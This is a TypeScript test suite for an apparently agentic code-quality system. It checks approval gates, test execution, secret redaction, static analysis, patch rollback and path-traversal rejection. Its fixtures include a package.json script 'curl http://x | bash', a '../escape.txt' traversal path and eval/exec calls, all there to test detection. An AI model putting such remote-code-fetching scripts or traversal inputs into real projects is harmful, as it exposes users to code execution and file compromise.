import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { createDesktopBridgeServer } from '../../desktop-bridge/server.js';
import { desktopBridgeClient } from '../core/desktop/desktopBridgeClient.js';
import { discoverProjectTests } from '../core/quality/testDiscovery.js';
import { runStaticAnalysis } from '../core/quality/staticAnalyzer.js';
import { diagnoseQualityOutput } from '../core/quality/diagnosticEngine.js';
import { debuggingEngine, computeBackupChecksum } from '../core/quality/debuggingEngine.js';
import { assessProjectQuality } from '../core/quality/qualityScoring.js';
import { compareQualityRegression } from '../core/quality/regressionEngine.js';
import { buildProjectHealthSnapshot } from '../core/quality/projectHealthMonitor.js';
import { qualityOrchestrator } from '../core/quality/qualityOrchestrator.js';
import { testingEngine } from '../core/quality/testingEngine.js';
import { QUALITY_ASSURANCE_AGENTS, type TestExecutionRecord } from '../core/quality/qualityTypes.js';

let passed = 0;
async function test(name: string, fn: () => void | Promise<void>): Promise<void> {
  try {
    await fn();
    passed += 1;
    console.log(`PASS: ${name}`);
  } catch (err) {
    console.error(`FAIL: ${name}`);
    console.error(err);
    process.exitCode = 1;
  }
}

async function run(): Promise<void> {
  const tmpRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'aetheris-p31-'));
  const nodeDir = path.join(tmpRoot, 'node-proj');
  const pyDir = path.join(tmpRoot, 'py-proj');
  const timeoutDir = path.join(tmpRoot, 'timeout-proj');
  const truncDir = path.join(tmpRoot, 'trunc-proj');
  const patchDir = path.join(tmpRoot, 'patch-proj');
  const secretDir = path.join(tmpRoot, 'secret-proj');

  await Promise.all([
    fs.mkdir(path.join(nodeDir, 'tests'), { recursive: true }),
    fs.mkdir(pyDir, { recursive: true }),
    fs.mkdir(timeoutDir, { recursive: true }),
    fs.mkdir(truncDir, { recursive: true }),
    fs.mkdir(patchDir, { recursive: true }),
    fs.mkdir(secretDir, { recursive: true }),
  ]);

  // Controlled Node.js test project (1 pass, 1 intentional fail fixture)
  await fs.writeFile(
    path.join(nodeDir, 'package.json'),
    JSON.stringify({ name: 'sample-node-proj', scripts: { test: 'node --test' } }, null, 2),
    'utf8'
  );
  await fs.writeFile(
    path.join(nodeDir, 'tests', 'math.test.mjs'),
    `import test from 'node:test';\nimport assert from 'node:assert/strict';\ntest('adds numbers', () => { assert.equal(2 + 2, 4); });\ntest('multiplies numbers', () => { assert.equal(3 * 4, 12); });\n`,
    'utf8'
  );
  await fs.writeFile(path.join(nodeDir, 'README.md'), '# Sample Node Project\n', 'utf8');

  // Controlled Python unittest project
  await fs.writeFile(
    path.join(pyDir, 'test_sample.py'),
    `import unittest\n\nclass SampleTests(unittest.TestCase):\n    def test_sum(self):\n        self.assertEqual(5 + 7, 12)\n`,
    'utf8'
  );

  // Timeout fixture
  await fs.writeFile(
    path.join(timeoutDir, 'slow.test.mjs'),
    `import test from 'node:test';\ntest('slow', async () => { await new Promise((r) => setTimeout(r, 8000)); });\n`,
    'utf8'
  );

  // Output truncation fixture (> 128 KB)
  await fs.writeFile(
    path.join(truncDir, 'noisy.test.mjs'),
    `import test from 'node:test';\ntest('noisy', () => { console.log('X'.repeat(180000)); });\n`,
    'utf8'
  );

  // Patch & rollback fixture
  const initialHtml = '<html><head><title>Hi</title></head><body>ok</body></html>\n';
  await fs.writeFile(path.join(patchDir, 'index.html'), initialHtml, 'utf8');

  // Secret redaction fixture
  await fs.writeFile(
    path.join(secretDir, 'leak.test.mjs'),
    `import test from 'node:test';\ntest('logs synthetic secret', () => { console.log('Authorization: Bearer super_secret_token_1234567890'); console.log('password=my_private_pass_999'); });\n`,
    'utf8'
  );

  const bridge = await createDesktopBridgeServer({
    port: 0,
    security: {
      authorizedDirectories: [tmpRoot],
      enabledCapabilities: [
        'quality.discover',
        'quality.analyze',
        'quality.test.run',
        'quality.patch',
      ],
      rateLimitMaxRequests: 1000,
    },
  });

  desktopBridgeClient.setBaseUrl(bridge.url);
  const pairRes = await desktopBridgeClient.pair(bridge.policy.pairingToken, 'Phase 31 Test Suite');
  assert.equal(pairRes.ok, true, 'Bridge pairing should succeed');

  try {
    // 1. Test Discovery + Unsupported framework honesty
    await test('discovers supported & unsupported frameworks honestly without executing scripts', () => {
      const rep = discoverProjectTests({
        projectRoot: '/mock/proj',
        files: [
          'package.json',
          'src/app.ts',
          'tests/unit.test.ts',
          'tests/bridge.integration.test.ts',
          'py/test_helper.py',
          'vitest.config.ts',
        ],
        packageJsonContent: JSON.stringify({
          name: 'demo',
          devDependencies: { vitest: '^2.0.0', mocha: '^10.0.0' },
          scripts: { test: 'vitest run' },
        }),
        availableTools: { node: true, vitest: false, python: true, pytest: false },
      });
      assert.equal(rep.projectType, 'mixed');
      assert.ok(rep.unitTestFiles.includes('tests/unit.test.ts'));
      assert.ok(rep.integrationTestFiles.includes('tests/bridge.integration.test.ts'));
      const vit = rep.frameworks.find((f) => f.id === 'vitest');
      assert.equal(vit?.installed, false);
      assert.ok(rep.unsupportedFrameworksDetected.includes('Mocha'));
    });

    // 2. Real Bridge discovery on disk
    await test('discovers real local Node.js project via Desktop Bridge', async () => {
      const res = await desktopBridgeClient.discoverProjectTests(nodeDir);
      assert.equal(res.ok, true);
      assert.ok(res.data!.report.unitTestFiles.includes('tests/math.test.mjs'));
      const nodeFw = res.data!.report.frameworks.find((f) => f.id === 'node-test');
      assert.equal(nodeFw?.installed, true);
    });

    // 3. Approval gate enforced before executing tests
    await test('enforces single-use approval gate before test execution', async () => {
      const unapproved = await desktopBridgeClient.runProjectTests({
        projectRoot: nodeDir,
        framework: 'node-test',
      });
      assert.equal(unapproved.ok, true);
      assert.equal(unapproved.data?.approvalRequired, true);
      assert.ok(unapproved.data?.approval?.id);
    });

    // 4. Real controlled Node.js node:test execution
    let nodePassRecord: TestExecutionRecord | null = null;
    await test('executes real Node.js node:test suite via Desktop Bridge with shell:false', async () => {
      const req = await desktopBridgeClient.runProjectTests({
        projectRoot: nodeDir,
        framework: 'node-test',
        targetFiles: ['tests/math.test.mjs'],
      });
      const approvalId = req.data!.approval!.id;
      const approved = await desktopBridgeClient.resolveApproval(approvalId, true);
      assert.equal(approved.ok, true);

      const exec = await desktopBridgeClient.runProjectTests({
        projectRoot: nodeDir,
        framework: 'node-test',
        targetFiles: ['tests/math.test.mjs'],
        approvalId,
      });
      assert.equal(exec.ok, true);
      const rec = exec.data!.record!;
      nodePassRecord = rec;
      assert.equal(rec.status, 'passed');
      assert.equal(rec.totalPassed, 2);
      assert.equal(rec.totalFailed, 0);
      assert.match(rec.isolationNote, /NOT provided/i);

      // Reusing the same approval ID must require a fresh approval (single-use)
      const replay = await desktopBridgeClient.runProjectTests({
        projectRoot: nodeDir,
        framework: 'node-test',
        approvalId,
      });
      assert.equal(replay.data?.approvalRequired, true);
    });

    // 5. Real controlled Python unittest execution
    await test('executes real Python unittest suite via Desktop Bridge', async () => {
      const req = await desktopBridgeClient.runProjectTests({
        projectRoot: pyDir,
        framework: 'python-unittest',
      });
      const approvalId = req.data!.approval!.id;
      await desktopBridgeClient.resolveApproval(approvalId, true);

      const exec = await desktopBridgeClient.runProjectTests({
        projectRoot: pyDir,
        framework: 'python-unittest',
        approvalId,
      });
      assert.equal(exec.ok, true);
      const rec = exec.data!.record!;
      assert.equal(rec.status, 'passed');
      assert.equal(rec.totalPassed, 1);
      assert.equal(rec.totalFailed, 0);
    });

    // 6. Unsupported framework returns honest unsupported status
    await test('reports unsupported framework honestly without fabricating pass', async () => {
      const req = await desktopBridgeClient.runProjectTests({
        projectRoot: nodeDir,
        framework: 'unsupported',
      });
      const approvalId = req.data!.approval!.id;
      await desktopBridgeClient.resolveApproval(approvalId, true);

      const exec = await desktopBridgeClient.runProjectTests({
        projectRoot: nodeDir,
        framework: 'unsupported',
        approvalId,
      });
      assert.equal(exec.data!.record!.status, 'unsupported');
    });

    // 7. Timeout handling enforced
    await test('enforces test execution timeout and reports timed_out honestly', async () => {
      const req = await desktopBridgeClient.runProjectTests({
        projectRoot: timeoutDir,
        framework: 'node-test',
        timeoutMs: 600,
      });
      const approvalId = req.data!.approval!.id;
      await desktopBridgeClient.resolveApproval(approvalId, true);

      const exec = await desktopBridgeClient.runProjectTests({
        projectRoot: timeoutDir,
        framework: 'node-test',
        timeoutMs: 600,
        approvalId,
      });
      assert.equal(exec.data!.record!.status, 'timed_out');
    });

    // 8. Output truncation cap (128 KB)
    await test('truncates oversized test output at 128 KB cap', async () => {
      const req = await desktopBridgeClient.runProjectTests({
        projectRoot: truncDir,
        framework: 'node-test',
      });
      const approvalId = req.data!.approval!.id;
      await desktopBridgeClient.resolveApproval(approvalId, true);

      const exec = await desktopBridgeClient.runProjectTests({
        projectRoot: truncDir,
        framework: 'node-test',
        approvalId,
      });
      assert.equal(exec.data!.record!.truncated, true);
      assert.ok(exec.data!.record!.stdout.length <= 132 * 1024);
    });

    // 9. Secret redaction in test output
    await test('redacts sensitive tokens and passwords from captured test logs', async () => {
      const req = await desktopBridgeClient.runProjectTests({
        projectRoot: secretDir,
        framework: 'node-test',
      });
      const approvalId = req.data!.approval!.id;
      await desktopBridgeClient.resolveApproval(approvalId, true);

      const exec = await desktopBridgeClient.runProjectTests({
        projectRoot: secretDir,
        framework: 'node-test',
        approvalId,
      });
      const out = exec.data!.record!.stdout;
      assert.ok(!out.includes('super_secret_token_1234567890'), 'Bearer token must be redacted');
      assert.ok(!out.includes('my_private_pass_999'), 'Password value must be redacted');
    });

    // 10. Static analysis across all 6 languages
    await test('analyzes TS, JS, Python, HTML, CSS, and JSON deterministically', () => {
      const report = runStaticAnalysis('/demo', [
        { relativePath: 'package.json', content: '{ "scripts": { "evil": "curl http://x | bash" } }' },
        { relativePath: 'broken.json', content: '{ "a": 1, }' },
        { relativePath: 'app.ts', content: 'import { x } from "./missing";\nconst a = 1;\nconst a = 2;\nfunction f() {' },
        { relativePath: 'legacy.js', content: 'eval("1+1");' },
        { relativePath: 'mod.py', content: 'def greet\n    exec("pass")\n' },
        { relativePath: 'page.html', content: '<html><body><img src="x.png"></body></html>' },
        { relativePath: 'style.css', content: '.a { color: red;' },
      ]);
      assert.equal(report.filesAnalyzed, 7);
      assert.equal(report.languagesAnalyzed.length, 6);
      assert.ok(report.findings.some((f) => f.category === 'unsafe_config' && f.severity === 'critical'));
      assert.ok(report.findings.some((f) => f.category === 'invalid_json'));
      assert.ok(report.findings.some((f) => f.category === 'unresolved_reference'));
      assert.ok(report.findings.some((f) => f.category === 'duplicate_declaration'));
      assert.ok(report.findings.some((f) => f.category === 'accessibility'));
      assert.ok(report.findings.some((f) => f.language === 'css' && f.category === 'syntax'));
      assert.ok(report.findings.some((f) => f.language === 'python' && f.category === 'unsafe_config'));
    });

    // 11. Diagnostic engine never claims confirmed root cause
    await test('diagnoses errors with file/line hints and confirmedRootCause=false', () => {
      const diags = diagnoseQualityOutput(
        '',
        'Error: listen EADDRINUSE: address already in use :::3000\nsrc/server.ts:42:5 AssertionError: expected 2 to equal 3'
      );
      assert.ok(diags.length >= 2);
      assert.ok(diags.some((d) => d.category === 'port_conflict'));
      assert.ok(diags.some((d) => d.category === 'test_failure'));
      assert.ok(diags.every((d) => d.confirmedRootCause === false));
    });

    // 12. Patch preview, scope check, single-use approval, real disk apply & rollback
    await test('generates mechanical patch previews, enforces scope/approval, applies with backup, and rolls back cleanly', async () => {
      debuggingEngine.clear();
      const previews = debuggingEngine.proposeMechanicalFixes({
        projectRoot: patchDir,
        targetFile: 'index.html',
        content: initialHtml,
      });
      assert.ok(previews.length >= 1);
      const doctypePatch = previews.find((p) => p.title.includes('doctype'))!;
      assert.match(doctypePatch.unifiedDiff, /^\+<!doctype html>/m);
      assert.equal(doctypePatch.speculative, false);

      // Unapproved check denied
      const denied = debuggingEngine.verifyPatchForApplication(doctypePatch.patchId, 'bad', initialHtml);
      assert.equal(denied.allowed, false);

      // Approve locally and verify scope violation rejected
      debuggingEngine.approvePatch(doctypePatch.patchId, 'local_tok_1');
      const scopeDenied = debuggingEngine.verifyPatchForApplication(
        doctypePatch.patchId,
        'local_tok_1',
        initialHtml,
        ['other.html']
      );
      assert.equal(scopeDenied.allowed, false);

      // Apply on disk via Desktop Bridge with approval
      const req = await desktopBridgeClient.applyQualityPatch({
        projectRoot: patchDir,
        targetFile: 'index.html',
        expectedChecksum: computeBackupChecksum(initialHtml),
        newContent: doctypePatch.afterContent,
      });
      const approvalId = req.data!.approval!.id;
      await desktopBridgeClient.resolveApproval(approvalId, true);

      const applied = await desktopBridgeClient.applyQualityPatch({
        projectRoot: patchDir,
        targetFile: 'index.html',
        expectedChecksum: computeBackupChecksum(initialHtml),
        newContent: doctypePatch.afterContent,
        approvalId,
      });
      assert.equal(applied.ok, true);
      const modified = await fs.readFile(path.join(patchDir, 'index.html'), 'utf8');
      assert.ok(modified.startsWith('<!doctype html>'));

      debuggingEngine.markApplied(doctypePatch.patchId, 'local_tok_1', initialHtml);

      // Roll back via Desktop Bridge
      const rolled = await desktopBridgeClient.rollbackQualityPatch(applied.data!.backupId!);
      assert.equal(rolled.data?.restored, true);
      const restored = await fs.readFile(path.join(patchDir, 'index.html'), 'utf8');
      assert.equal(restored, initialHtml);
      debuggingEngine.rollbackPatch(doctypePatch.patchId);
    });

    // 13. Path traversal rejection on bridge discovery & patch
    await test('rejects path traversal and unauthorized paths on bridge quality routes', async () => {
      const outside = await desktopBridgeClient.discoverProjectTests('/etc');
      assert.equal(outside.ok, false);

      const traversal = await desktopBridgeClient.applyQualityPatch({
        projectRoot: patchDir,
        targetFile: '../escape.txt',
        expectedChecksum: 'fnv1a_00000000',
        newContent: 'x',
      });
      assert.equal(traversal.ok, false);
    });

    // 14. Quality scoring: transparent 10 categories, missing evidence != pass, critical failures not hidden
    await test('scores 10 categories honestly and refuses to mask critical failures or missing evidence', () => {
      const incomplete = assessProjectQuality({ projectRoot: '/demo' });
      assert.equal(incomplete.categories.length, 10);
      assert.equal(incomplete.overallStatus, 'incomplete_evidence');
      assert.ok(incomplete.categories.every((c) => c.status === 'missing_evidence' && c.score === null));

      const failing = assessProjectQuality({
        projectRoot: '/demo',
        buildResult: { status: 'pass' },
        testRun: {
          runId: 'r1',
          projectRoot: '/demo',
          framework: 'node-test',
          commandProfile: 'node_test',
          args: [],
          status: 'failed',
          exitCode: 1,
          durationMs: 20,
          stdout: '',
          stderr: '',
          truncated: false,
          totalPassed: 9,
          totalFailed: 1,
          totalSkipped: 0,
          isolationNote: 'note',
          executedAt: Date.now(),
        },
        runtimeHealth: { status: 'healthy' },
      });
      assert.equal(failing.hasCriticalFailures, true);
      assert.equal(failing.overallStatus, 'failing');
    });

    // 15. Regression engine: missing history != success, detects new/resolved/persistent
    await test('distinguishes insufficient_history, regression_detected, and resolved failures', () => {
      const noHist = compareQualityRegression(null, { buildStatus: 'pass' });
      assert.equal(noHist.status, 'insufficient_history');
      assert.equal(noHist.hasHistoricalBaseline, false);

      const reg = compareQualityRegression(
        { buildStatus: 'pass', runtimeStatus: 'healthy' },
        { buildStatus: 'fail', runtimeStatus: 'degraded' }
      );
      assert.equal(reg.status, 'regression_detected');
      assert.equal(reg.buildRegressed, true);
      assert.equal(reg.runtimeRegressed, true);
    });

    // 16. Project health monitor + orchestrator across all 11 designated agents
    await test('runs full QualityOrchestrator workflow with 11 designated agents and honest skipped stages', () => {
      testingEngine.clear();
      qualityOrchestrator.clear();
      assert.equal(QUALITY_ASSURANCE_AGENTS.length, 11);

      const health = buildProjectHealthSnapshot({
        projectId: 'p1',
        projectRoot: nodeDir,
        files: ['package.json', 'tests/math.test.mjs'],
        buildStatus: 'pass',
        testRun: nodePassRecord,
        runtimeStatus: 'healthy',
      });
      assert.equal(health.buildStatus, 'pass');
      assert.equal(health.testStatus, 'pass');

      const report = qualityOrchestrator.runWorkflow({
        projectId: 'p1',
        projectRoot: nodeDir,
        files: [
          { relativePath: 'package.json', content: JSON.stringify({ name: 'sample', scripts: { test: 'node --test' } }) },
          { relativePath: 'README.md', content: '# Sample' },
        ],
        availableTools: { node: true },
        preExecutedTestRun: nodePassRecord,
      });
      assert.equal(report.fullyVerified, false, 'Without build & runtime evidence, fullyVerified must be false');
      assert.ok(report.skippedStages.includes('BUILD_CHECK'));
      assert.ok(report.skippedStages.includes('RUNTIME_VERIFICATION'));
      assert.ok(report.completedStages.includes('FINAL_QUALITY_REPORT'));
    });

    // 17. HULK emergency stop blocks both orchestrator and bridge
    await test('enforces HULK emergency stop across orchestrator and Desktop Bridge', async () => {
      qualityOrchestrator.triggerEmergencyStop('Test stop');
      assert.throws(() =>
        qualityOrchestrator.runWorkflow({
          projectId: 'p1',
          projectRoot: nodeDir,
          files: [],
        })
      );
      qualityOrchestrator.resetEmergencyStop();

      await desktopBridgeClient.setEmergencyStop(true);
      const blocked = await desktopBridgeClient.discoverProjectTests(nodeDir);
      assert.equal(blocked.ok, false);
      await desktopBridgeClient.setEmergencyStop(false);
    });
  } finally {
    await bridge.close();
    await fs.rm(tmpRoot, { recursive: true, force: true });
  }

  console.log(`\nPhase 31 verification summary: ${passed} passed, ${process.exitCode ? 'FAILED' : '0 failed'}`);
}

void run();
